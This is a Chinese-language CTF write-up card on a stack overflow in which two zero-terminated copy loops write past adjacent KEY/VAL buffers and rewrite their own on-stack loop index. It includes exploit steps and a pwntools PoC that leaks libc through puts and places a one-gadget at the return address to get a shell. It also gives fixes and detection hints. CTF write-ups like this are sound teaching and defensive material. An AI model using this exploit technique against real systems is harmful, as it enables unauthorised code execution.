---
id: ctf-pwn-zero-terminated-double-copy-index-overflow
title: 零截断字符循环双拷贝叠加溢出：KEY/VAL 两段拷贝共用栈上 16 位索引变量，payload 恰好回写索引即可越过 0x200 改返回地址
type: scenario
domain: ctf
path: ctf/pwn
technique: zero-terminated-loop-double-copy-index-variable-overflow
tags:
- ctf
- pwn
- stack-overflow
- memcpy-loop
- index-variable
- ret2libc
- amd64
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1088
  verified_at: '2026-12-12T21:18:21+08:00'
  notes: '已对照原文（无图）核对 compare 反编译：buf[0x200]/KEY/ VAL[0x20E] 相邻、i 位于 rbp-2，两处 for(i=5;buf[i];++i) 遇 0 截止循环叠加越界；exp 以 KEY: 载荷在源偏移 0x18 放入 13 02 回写索引、8 字节间隔填 saved rbp、p64(one_gadget 0x4f302+base) 落 ret、VAL 段 b*0x1FB 驱动第二循环，与卡片 PoC 一致；puts 泄露入口亦与原文相符。'
url: /docs/ctf/pwn/ctf-pwn-zero-terminated-double-copy-index-overflow/
draft: false
kb_aliases:
- KEY VAL 双拷贝溢出
- 循环拷贝 index 变量控制在栈上
- 零字节截断拷贝越界
- compare 函数栈溢出绕过长度限制
---

## 一句话结论

当程序用 `for (i = 5; buf[i]; ++i) X[i-5] = buf[i]` 这类「遇 0 截止」的字符循环把两次 0x200 读入分别拷进相邻的 KEY、VAL 两块栈缓冲，且循环索引 `i`（16 位）就放在 VAL 上方（rbp-2）时，单次 read 的 0x200 上限被绕过：第二次拷贝会一路写上返回地址，途中覆盖到 `i` 自身；只要在拷贝流里预置 `i` 目标值（如 0x0213）的字节，让循环在路过索引变量时正好把它写回原值，循环就能继续，最终在返回地址处写入 one-gadget 等目标完成利用。

## 原理

- **栈布局决定越界**：`buf[0x200]` 在 rbp-0x610、`KEY[0x200]` 在 rbp-0x410、`VAL[0x20E]` 在 rbp-0x210，16 位循环变量 `i` 在 rbp-0x2；两次 `read(0, buf, 0x200)` 都只读 0x200，但拷贝循环以 `buf[i] != 0` 为终止条件，而非读取长度。
- **零截断拷贝的"自供给"**：buf 的 0x200 字节若无 0，第一次循环写到 KEY 末端的下标继续读 `buf[0x200...]` 时，读到的正是刚写入的 KEY 数据（buf 与 KEY 相邻），循环可以不断继续；第二次循环同理从 buf 走进 KEY/VAL 区域，把 KEY 里的内容继续拷进 VAL 及栈上方。
- **索引变量是拦路虎也是钥匙**：第二次拷贝沿 VAL 向上写时，会在 VAL[0x20E] 处写到 `i` 本身（rbp-2）。若随意覆盖，循环计数会被破坏、无法抵达返回地址；payload 在该位置放入与原计数值相同的两字节（原文 0x0213，小端 `\x13\x02`），循环路过时把 `i` 写回原值，`++i` 后照常继续，于是拷贝可越过 VAL 抵达 saved rbp/ret。
- **为什么能拿 shell**：main 先泄露 `puts` 地址（输入格式错误时打印 puts 指针）得到 libc 基址；发送 4 字节 `\x00` 进入 `compare()`，两次 read 触发上述拷贝溢出，在 ret 位置写入 one-gadget（原文 `libc_base + 0x4f302`）直接执行。
- **精确终止**：循环最终会吃到某个 0 字节（地址/填充中的 0）才停下，构造时要让该 0 出现在目标写完之后；原文用 0x200 字节非零填充 + 目标地址内嵌 0 控制停止点。

## 触发条件

- 栈上存在「read 限长 + 遇 0 截止拷贝循环」的组合，且缓冲相邻、循环变量位于可被拷贝路径覆盖的位置。
- 能先获得 libc 泄露（本程序用 puts 指针），并知道 one-gadget/ROP 目标。
- 两次 read 的内容可控且允许包含任意字节（不含换行截断，原文走 read 而非 scanf）。
- amd64、无 canary 或 canary 不在被覆盖路径上（原文 compare 函数无 canary）。

## 利用步骤

1. 先发错误长度的输入触发表情错误的 puts 泄露，收 puts 地址算 libc 基址。
2. 发送 4 字节全 0，使 main 进入 compare()。
3. 第一次发送 `KEY: ` + 精心构造的 0x200 字节：其中在对应偏移放入 `\x13\x02`（让循环路过 i 时回写 0x0213）与 one-gadget 地址等目标字节，其余用非零字节填充。
4. 第二次发送 `VAL: ` + 非零填充，驱动第二次拷贝越过 VAL、i、saved rbp，最终把返回地址改成 one-gadget。
5. 退出 compare 返回时执行 one-gadget 拿 shell；若 one-gadget 条件不满足，改为 ROP 链（需重新设计停止点）。

## PoC

```python
from pwn import *
context(arch='amd64', os='linux')
r = remote(HOST, PORT)
r.send('abcd')                                  # 触发 puts 泄露
puts = u64(r.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
libc = ELF('./libc-2.27.so'); base = puts - libc.sym['puts']

r.send(b'\x00' * 4)                             # 进入 compare()
payload  = b'KEY: ' + b'c' * 19 + b'\x13\x02'   # 回写循环变量 i = 0x213
payload += b'a' * 8 + p64(base + 0x4f302)       # one_gadget 落在 ret
payload = payload.ljust(0x200, b'a')
r.send(payload)
r.send(b'VAL: ' + b'b' * (0x200 - 5))           # 第二次拷贝驱动越界
r.interactive()
```

（偏移 0x13/0x02 与 8 字节间隔按原文栈布局；实际需按目标二进制重新定位 i 与 ret 的相对距离。）

## 变体与关联

- 变体：索引变量为 32/64 位或位置不同，需按同样思路在拷贝流对应偏移写入原值；若两块缓冲不相邻，可用其中一块先垫出"自供给"数据。
- 变体：把 one-gadget 换成 ROP 链/ret2libc 时，循环停止点与 0 字节位置要重新计算。
- 关联：栈溢出与 ret2libc 基础见 [[ctf-pwn-blind-negative-length-stack-leak-debug-write-ret2libc]]；同类"拷贝循环越界"见 [[ctf-pwn-array-tail-offbyone-overwrite-loop-index-libc-leak-rop]]。
- 边界：canary/ASLR 场景需要先泄露；若编译器把循环变量放寄存器或拷贝改用 memcpy(n)，技巧不成立。

## 检测与防御

- 修复：拷贝用 `memcpy` 并按实际长度限制，或循环显式带上限 `i < sizeof(dst)`；循环变量放寄存器/局部不落栈；开启 canary 与 FORTIFY。
- 检测（出题/服务侧）：多次连接发送全非零 0x200 块、携带 `KEY: `/`VAL: ` 前缀且长度恰满；随后进程流被劫持。
